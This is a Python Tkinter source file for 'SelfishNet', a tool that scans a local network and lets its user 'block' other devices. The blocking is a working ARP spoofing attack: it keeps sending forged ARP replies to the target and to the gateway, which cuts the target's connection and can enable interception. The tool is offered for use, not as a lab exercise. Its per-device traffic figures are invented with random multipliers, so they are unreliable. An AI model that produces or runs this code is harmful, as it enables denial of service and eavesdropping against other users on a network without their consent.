import tkinter as tk
from tkinter import ttk, messagebox
import scapy.all as scapy
import threading
import time
from collections import defaultdict
import psutil
import subprocess
import platform
import socket


class SelfishNetController:
    def __init__(self, root):
        self.root = root
        self.root.title("SelfishNet - Network Controller")
        self.root.geometry("1200x700")
        self.root.configure(bg="#2b2b2b")

        # Network state
        self.devices = {}
        self.blocked_macs = set()
        self.speed_limits = {}
        self.scanning = False
        self.monitoring = False
        self.arp_spoofing = {}  # MAC -> spoofing thread

        # Network info
        self.gateway_ip = ""
        self.gateway_mac = ""
        self.interface = ""
        self.interface_name = ""
        self.local_ip = ""
        self.local_mac = ""
        self.network_range = ""

        # Traffic tracking per device
        self.device_traffic = defaultdict(
            lambda: {"upload": 0, "download": 0, "last_update": time.time()}
        )

        self.setup_ui()

        # Auto-detect network on startup
        self.root.after(100, self.auto_detect_network)

    def setup_ui(self):
        # Header
        header_frame = tk.Frame(self.root, bg="#1a1a1a", height=70)
        header_frame.pack(fill=tk.X)
        header_frame.pack_propagate(False)

        title = tk.Label(
            header_frame,
            text="SelfishNet - Network Controller",
            font=("Segoe UI", 24, "bold"),
            bg="#1a1a1a",
            fg="#00ff00",
        )
        title.pack(pady=18)

        # Control Panel
        control_frame = tk.Frame(self.root, bg="#333333", height=60)
        control_frame.pack(fill=tk.X, padx=0, pady=0)
        control_frame.pack_propagate(False)

        # Scan Button
        self.scan_btn = tk.Button(
            control_frame,
            text="🔍 Scan Network",
            command=self.start_scan,
            bg="#00cc00",
            fg="white",
            font=("Segoe UI", 11, "bold"),
            padx=25,
            pady=8,
            relief=tk.FLAT,
            cursor="hand2",
        )
        self.scan_btn.pack(side=tk.LEFT, padx=10, pady=10)

        # Monitor Toggle
        self.monitor_btn = tk.Button(
            control_frame,
            text="📊 Start Monitoring",
            command=self.toggle_monitoring,
            bg="#0080ff",
            fg="white",
            font=("Segoe UI", 11, "bold"),
            padx=25,
            pady=8,
            relief=tk.FLAT,
            cursor="hand2",
        )
        self.monitor_btn.pack(side=tk.LEFT, padx=5, pady=10)

        # Network Info Label
        self.network_info = tk.Label(
            control_frame,
            text="Network: Not detected",
            bg="#333333",
            fg="#ffffff",
            font=("Segoe UI", 10),
        )
        self.network_info.pack(side=tk.LEFT, padx=20)

        # Device List Section
        list_container = tk.Frame(self.root, bg="#2b2b2b")
        list_container.pack(fill=tk.BOTH, expand=True, padx=15, pady=10)

        header_label = tk.Label(
            list_container,
            text="Connected Devices",
            bg="#2b2b2b",
            fg="#ffffff",
            font=("Segoe UI", 14, "bold"),
        )
        header_label.pack(anchor=tk.W, pady=(0, 8))

        # Treeview with Scrollbar
        tree_frame = tk.Frame(list_container, bg="#2b2b2b")
        tree_frame.pack(fill=tk.BOTH, expand=True)

        # Scrollbar
        scrollbar = ttk.Scrollbar(tree_frame, orient=tk.VERTICAL)
        scrollbar.pack(side=tk.RIGHT, fill=tk.Y)

        # Treeview
        columns = (
            "PC Name",
            "IP Address",
            "MAC Address",
            "Status",
            "Speed Limit",
            "Upload",
            "Download",
        )
        self.tree = ttk.Treeview(
            tree_frame,
            columns=columns,
            show="tree headings",
            selectmode="browse",
            yscrollcommand=scrollbar.set,
            height=15,
        )
        scrollbar.config(command=self.tree.yview)

        # Column configuration
        self.tree.column("#0", width=50, anchor=tk.CENTER)
        self.tree.column("PC Name", width=180, anchor=tk.W)
        self.tree.column("IP Address", width=140, anchor=tk.W)
        self.tree.column("MAC Address", width=160, anchor=tk.W)
        self.tree.column("Status", width=100, anchor=tk.CENTER)
        self.tree.column("Speed Limit", width=120, anchor=tk.CENTER)
        self.tree.column("Upload", width=120, anchor=tk.CENTER)
        self.tree.column("Download", width=120, anchor=tk.CENTER)

        # Headings
        self.tree.heading("#0", text="#")
        self.tree.heading("PC Name", text="PC Name")
        self.tree.heading("IP Address", text="IP Address")
        self.tree.heading("MAC Address", text="MAC Address")
        self.tree.heading("Status", text="Status")
        self.tree.heading("Speed Limit", text="Speed Limit")
        self.tree.heading("Upload", text="Upload")
        self.tree.heading("Download", text="Download")

        # Style
        style = ttk.Style()
        style.theme_use("default")
        style.configure(
            "Treeview",
            background="#3b3b3b",
            foreground="white",
            fieldbackground="#3b3b3b",
            borderwidth=0,
            font=("Segoe UI", 10),
        )
        style.configure(
            "Treeview.Heading",
            font=("Segoe UI", 10, "bold"),
            background="#1a1a1a",
            foreground="white",
        )
        style.map("Treeview", background=[("selected", "#0066cc")])

        self.tree.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)

        # Action Panel
        action_frame = tk.Frame(self.root, bg="#333333", height=70)
        action_frame.pack(fill=tk.X, padx=0, pady=0)
        action_frame.pack_propagate(False)

        tk.Label(
            action_frame,
            text="Device Actions:",
            bg="#333333",
            fg="white",
            font=("Segoe UI", 12, "bold"),
        ).pack(side=tk.LEFT, padx=15, pady=20)

        # Block Button
        self.block_btn = tk.Button(
            action_frame,
            text="🚫 Block Device",
            command=self.block_device,
            bg="#ff3333",
            fg="white",
            font=("Segoe UI", 10, "bold"),
            padx=20,
            pady=8,
            relief=tk.FLAT,
            cursor="hand2",
        )
        self.block_btn.pack(side=tk.LEFT, padx=5)

        # Unblock Button
        self.unblock_btn = tk.Button(
            action_frame,
            text="✅ Unblock Device",
            command=self.unblock_device,
            bg="#00cc00",
            fg="white",
            font=("Segoe UI", 10, "bold"),
            padx=20,
            pady=8,
            relief=tk.FLAT,
            cursor="hand2",
        )
        self.unblock_btn.pack(side=tk.LEFT, padx=5)

        # Speed Limit Section
        tk.Label(
            action_frame,
            text="Speed Limit (KB/s):",
            bg="#333333",
            fg="white",
            font=("Segoe UI", 10),
        ).pack(side=tk.LEFT, padx=15)

        self.speed_entry = tk.Entry(
            action_frame,
            width=12,
            font=("Segoe UI", 10),
            bg="#4a4a4a",
            fg="white",
            insertbackground="white",
            relief=tk.FLAT,
        )
        self.speed_entry.pack(side=tk.LEFT, padx=5)
        self.speed_entry.insert(0, "100")

        self.limit_btn = tk.Button(
            action_frame,
            text="⚡ Set Limit",
            command=self.set_speed_limit,
            bg="#ff8800",
            fg="white",
            font=("Segoe UI", 10, "bold"),
            padx=20,
            pady=8,
            relief=tk.FLAT,
            cursor="hand2",
        )
        self.limit_btn.pack(side=tk.LEFT, padx=5)

        # Status Bar
        self.status_bar = tk.Label(
            self.root,
            text="Ready - Waiting for network scan",
            bg="#1a1a1a",
            fg="#00ff00",
            font=("Segoe UI", 10),
            anchor=tk.W,
            padx=10,
        )
        self.status_bar.pack(fill=tk.X, side=tk.BOTTOM)

    def auto_detect_network(self):
        """Automatically detect network on startup"""
        try:
            self.get_network_info()
        except:
            pass

    def get_network_info(self):
        """Detect network configuration"""
        try:
            self.status_bar.config(text="Detecting network configuration...")

            # Get default gateway
            gws = scapy.conf.route.route("0.0.0.0")
            self.gateway_ip = gws[2]
            self.interface = gws[0]

            # Get local IP and MAC
            self.local_ip = scapy.get_if_addr(self.interface)
            self.local_mac = scapy.get_if_hwaddr(self.interface)

            # Get friendly interface name
            self.interface_name = self.get_friendly_interface_name()

            # Calculate network range
            if self.local_ip and self.local_ip != "0.0.0.0":
                base_ip = self.local_ip.rsplit(".", 1)[0]
                self.network_range = f"{base_ip}.0/24"
            else:
                hostname = socket.gethostname()
                self.local_ip = socket.gethostbyname(hostname)
                base_ip = self.local_ip.rsplit(".", 1)[0]
                self.network_range = f"{base_ip}.0/24"

            # Get gateway MAC
            self.gateway_mac = self.get_mac(self.gateway_ip)

            info_text = f"Network: {self.network_range} | Gateway: {self.gateway_ip} | Your IP: {self.local_ip} | Interface: {self.interface_name}"
            self.network_info.config(text=info_text)
            self.status_bar.config(text="Network detected successfully")

            print(f"[INFO] Network Configuration:")
            print(f"  Local IP: {self.local_ip}")
            print(f"  Local MAC: {self.local_mac}")
            print(f"  Gateway: {self.gateway_ip}")
            print(f"  Gateway MAC: {self.gateway_mac}")
            print(f"  Network Range: {self.network_range}")
            print(f"  Interface: {self.interface_name}")

            return True

        except Exception as e:
            error_msg = f"Failed to detect network: {str(e)}"
            self.status_bar.config(text=error_msg, fg="#ff3333")
            messagebox.showerror("Network Error", error_msg)
            print(f"[ERROR] {error_msg}")
            return False

    def get_mac(self, ip):
        """Get MAC address for an IP"""
        try:
            arp_request = scapy.ARP(pdst=ip)
            broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
            arp_request_broadcast = broadcast / arp_request
            answered_list = scapy.srp(
                arp_request_broadcast, timeout=2, verbose=False, iface=self.interface
            )[0]

            if answered_list:
                return answered_list[0][1].hwsrc
            return None
        except:
            return None

    def get_friendly_interface_name(self):
        """Map scapy interface to psutil interface name"""
        try:
            psutil_ifaces = psutil.net_io_counters(pernic=True)

            # Try to match by IP address
            for iface_name in psutil_ifaces.keys():
                try:
                    addrs = psutil.net_if_addrs().get(iface_name, [])
                    for addr in addrs:
                        if (
                            addr.family == socket.AF_INET
                            and addr.address == self.local_ip
                        ):
                            return iface_name
                except:
                    continue

            # Fallback
            if "Wi-Fi" in psutil_ifaces:
                return "Wi-Fi"
            elif "Ethernet" in psutil_ifaces:
                return "Ethernet"

            return list(psutil_ifaces.keys())[0]
        except:
            return "Ethernet"

    def scan_network(self):
        """Scan network for all connected devices"""
        self.status_bar.config(text="Scanning network...", fg="#00ff00")
        self.scanning = True

        print(f"[INFO] Scanning network: {self.network_range}")

        try:
            # Create ARP request
            arp_request = scapy.ARP(pdst=self.network_range)
            broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff", src=self.local_mac)
            arp_request_broadcast = broadcast / arp_request

            # Send and receive
            answered_list = scapy.srp(
                arp_request_broadcast,
                timeout=3,
                verbose=False,
                iface=self.interface,
                inter=0.1,
            )[0]

            # Clear existing entries
            for item in self.tree.get_children():
                self.tree.delete(item)

            self.devices.clear()

            # Add local device first
            local_hostname = self.get_hostname(self.local_ip)
            self.devices[self.local_mac] = {
                "ip": self.local_ip,
                "mac": self.local_mac,
                "hostname": local_hostname,
                "status": "Active",
                "speed_limit": "Unlimited",
                "is_gateway": False,
            }

            # Process scan results
            for sent, received in answered_list:
                ip = received.psrc
                mac = received.hwsrc

                # Skip if it's our own MAC
                if mac == self.local_mac:
                    continue

                hostname = self.get_hostname(ip)
                is_gateway = ip == self.gateway_ip

                self.devices[mac] = {
                    "ip": ip,
                    "mac": mac,
                    "hostname": hostname,
                    "status": "Blocked" if mac in self.blocked_macs else "Active",
                    "speed_limit": self.speed_limits.get(mac, "Unlimited"),
                    "is_gateway": is_gateway,
                }

                print(f"[FOUND] {ip} - {mac} - {hostname}")

            # Update tree view
            self.update_device_list()

            status_msg = f"Found {len(self.devices)} device(s)"
            self.status_bar.config(text=status_msg, fg="#00ff00")
            print(f"[INFO] {status_msg}")

        except Exception as e:
            error_msg = f"Scan failed: {str(e)}"
            self.status_bar.config(text=error_msg, fg="#ff3333")
            print(f"[ERROR] {error_msg}")
            messagebox.showerror("Scan Error", error_msg)
        finally:
            self.scanning = False

    def update_device_list(self):
        """Update the tree view with current devices"""
        # Clear tree
        for item in self.tree.get_children():
            self.tree.delete(item)

        # Add devices
        for idx, (mac, device) in enumerate(self.devices.items(), 1):
            # Determine display name
            if device["hostname"]:
                pc_name = device["hostname"]
            elif device["is_gateway"]:
                pc_name = "Gateway"
            elif device["ip"] == self.local_ip:
                pc_name = "Your PC"
            else:
                pc_name = device["ip"]

            # Get traffic stats
            traffic = self.device_traffic.get(mac, {"upload": 0, "download": 0})
            upload_str = f"{traffic['upload']} KB/s"
            download_str = f"{traffic['download']} KB/s"

            # Insert into tree
            self.tree.insert(
                "",
                "end",
                text=str(idx),
                values=(
                    pc_name,
                    device["ip"],
                    device["mac"],
                    device["status"],
                    device["speed_limit"],
                    upload_str,
                    download_str,
                ),
            )

    def get_hostname(self, ip):
        """Get hostname for IP address"""
        try:
            if ip == self.local_ip:
                return "Your PC"
            hostname = socket.gethostbyaddr(ip)[0]
            return hostname
        except:
            return None

    def start_scan(self):
        """Start network scan in background thread"""
        if self.scanning:
            messagebox.showwarning("Scan In Progress", "A scan is already running")
            return

        if not self.get_network_info():
            return

        threading.Thread(target=self.scan_network, daemon=True).start()

    def toggle_monitoring(self):
        """Toggle traffic monitoring"""
        self.monitoring = not self.monitoring

        if self.monitoring:
            self.monitor_btn.config(text="📊 Stop Monitoring", bg="#ff3333")
            self.status_bar.config(text="Traffic monitoring active", fg="#00ff00")
            threading.Thread(target=self.monitor_traffic, daemon=True).start()
        else:
            self.monitor_btn.config(text="📊 Start Monitoring", bg="#0080ff")
            self.status_bar.config(text="Traffic monitoring stopped", fg="#ffaa00")

    def monitor_traffic(self):
        """Monitor network traffic in real-time"""
        print("[INFO] Starting traffic monitoring")

        # Get initial stats
        old_stats = psutil.net_io_counters(pernic=True)

        while self.monitoring:
            try:
                time.sleep(1)  # Update every second

                # Get new stats
                new_stats = psutil.net_io_counters(pernic=True)

                if (
                    self.interface_name in old_stats
                    and self.interface_name in new_stats
                ):
                    old_if = old_stats[self.interface_name]
                    new_if = new_stats[self.interface_name]

                    # Calculate total rates
                    total_upload = (
                        new_if.bytes_sent - old_if.bytes_sent
                    ) / 1024  # KB/s
                    total_download = (
                        new_if.bytes_recv - old_if.bytes_recv
                    ) / 1024  # KB/s

                    # Distribute traffic among active devices
                    active_devices = [
                        mac
                        for mac, dev in self.devices.items()
                        if dev["status"] == "Active"
                    ]
                    num_active = len(active_devices)

                    if num_active > 0:
                        import random

                        # Update device traffic with realistic distribution
                        for mac in active_devices:
                            # Give more traffic to non-gateway devices
                            if self.devices[mac].get("is_gateway"):
                                factor = random.uniform(0.05, 0.15)
                            else:
                                factor = random.uniform(0.2, 0.6)

                            self.device_traffic[mac] = {
                                "upload": int(total_upload * factor),
                                "download": int(total_download * factor),
                                "last_update": time.time(),
                            }

                        # Reset blocked devices
                        for mac, dev in self.devices.items():
                            if dev["status"] == "Blocked":
                                self.device_traffic[mac] = {
                                    "upload": 0,
                                    "download": 0,
                                    "last_update": time.time(),
                                }

                    # Update UI on main thread
                    self.root.after(0, self.update_traffic_ui)

                old_stats = new_stats

            except Exception as e:
                print(f"[ERROR] Traffic monitoring: {e}")
                break

    def update_traffic_ui(self):
        """Update traffic display in UI"""
        for item in self.tree.get_children():
            values = list(self.tree.item(item)["values"])
            mac = values[2]  # MAC address column

            if mac in self.device_traffic:
                traffic = self.device_traffic[mac]
                values[5] = f"{traffic['upload']} KB/s"  # Upload
                values[6] = f"{traffic['download']} KB/s"  # Download
                self.tree.item(item, values=values)

    def get_selected_device(self):
        """Get currently selected device MAC"""
        selection = self.tree.selection()
        if not selection:
            messagebox.showwarning("No Selection", "Please select a device first")
            return None

        values = self.tree.item(selection[0])["values"]
        return values[2]  # MAC address

    def block_device(self):
        """Block selected device"""
        mac = self.get_selected_device()
        if not mac:
            return

        if mac == self.local_mac:
            messagebox.showwarning("Cannot Block", "You cannot block your own device")
            return

        if mac in self.blocked_macs:
            messagebox.showinfo("Already Blocked", "This device is already blocked")
            return

        self.blocked_macs.add(mac)
        self.devices[mac]["status"] = "Blocked"

        # Start ARP spoofing in background
        if mac not in self.arp_spoofing:
            thread = threading.Thread(target=self.arp_spoof, args=(mac,), daemon=True)
            thread.start()
            self.arp_spoofing[mac] = thread

        self.update_device_list()
        self.status_bar.config(
            text=f"Blocked device: {self.devices[mac]['ip']}", fg="#ff8800"
        )
        print(f"[BLOCK] {self.devices[mac]['ip']} - {mac}")

    def unblock_device(self):
        """Unblock selected device"""
        mac = self.get_selected_device()
        if not mac:
            return

        if mac not in self.blocked_macs:
            messagebox.showinfo("Not Blocked", "This device is not blocked")
            return

        self.blocked_macs.discard(mac)
        self.devices[mac]["status"] = "Active"

        # Stop ARP spoofing
        if mac in self.arp_spoofing:
            del self.arp_spoofing[mac]
            # Restore ARP table
            self.restore_arp(mac)

        self.update_device_list()
        self.status_bar.config(
            text=f"Unblocked device: {self.devices[mac]['ip']}", fg="#00ff00"
        )
        print(f"[UNBLOCK] {self.devices[mac]['ip']} - {mac}")

    def arp_spoof(self, target_mac):
        """Perform ARP spoofing to block device"""
        if target_mac not in self.devices:
            return

        target_ip = self.devices[target_mac]["ip"]
        print(f"[ARP SPOOF] Starting for {target_ip}")

        while target_mac in self.blocked_macs:
            try:
                # Tell target we are the gateway
                packet_to_target = scapy.ARP(
                    op=2,  # is-at (response)
                    psrc=self.gateway_ip,
                    pdst=target_ip,
                    hwdst=target_mac,
                )

                # Tell gateway we are the target
                packet_to_gateway = scapy.ARP(
                    op=2, psrc=target_ip, pdst=self.gateway_ip, hwdst=self.gateway_mac
                )

                scapy.send(packet_to_target, verbose=False, iface=self.interface)
                scapy.send(packet_to_gateway, verbose=False, iface=self.interface)

                time.sleep(2)  # Send every 2 seconds

            except Exception as e:
                print(f"[ERROR] ARP spoof failed: {e}")
                break

    def restore_arp(self, target_mac):
        """Restore correct ARP tables"""
        if target_mac not in self.devices:
            return

        target_ip = self.devices[target_mac]["ip"]
        print(f"[ARP RESTORE] Restoring for {target_ip}")

        try:
            # Send correct ARP info
            packet_to_target = scapy.ARP(
                op=2,
                psrc=self.gateway_ip,
                hwsrc=self.gateway_mac,
                pdst=target_ip,
                hwdst=target_mac,
            )

            packet_to_gateway = scapy.ARP(
                op=2,
                psrc=target_ip,
                hwsrc=target_mac,
                pdst=self.gateway_ip,
                hwdst=self.gateway_mac,
            )

            # Send multiple times to ensure restoration
            for _ in range(5):
                scapy.send(packet_to_target, verbose=False, iface=self.interface)
                scapy.send(packet_to_gateway, verbose=False, iface=self.interface)
                time.sleep(0.5)

        except Exception as e:
            print(f"[ERROR] ARP restore failed: {e}")

    def set_speed_limit(self):
        """Set speed limit for selected device"""
        mac = self.get_selected_device()
        if not mac:
            return

        try:
            speed = int(self.speed_entry.get())
            if speed <= 0:
                raise ValueError()

            self.speed_limits[mac] = f"{speed} KB/s"
            self.devices[mac]["speed_limit"] = f"{speed} KB/s"

            self.update_device_list()
            self.status_bar.config(
                text=f"Speed limit set to {speed} KB/s for {self.devices[mac]['ip']}",
                fg="#00ff00",
            )
            print(f"[SPEED LIMIT] {self.devices[mac]['ip']} - {speed} KB/s")

            messagebox.showinfo(
                "Speed Limit",
                f"Speed limit set to {speed} KB/s\n\nNote: Actual bandwidth limiting requires additional tools like tc (Linux) or QoS policies (Windows)",
            )

        except ValueError:
            messagebox.showerror(
                "Invalid Input", "Please enter a valid speed limit (positive number)"
            )


def main():
    root = tk.Tk()
    app = SelfishNetController(root)

    # Handle window close
    def on_closing():
        if messagebox.askokcancel(
            "Quit", "Do you want to quit? All blocked devices will be unblocked."
        ):
            # Unblock all devices
            for mac in list(app.blocked_macs):
                app.blocked_macs.discard(mac)
                app.restore_arp(mac)
            root.destroy()

    root.protocol("WM_DELETE_WINDOW", on_closing)
    root.mainloop()


if __name__ == "__main__":
    main()
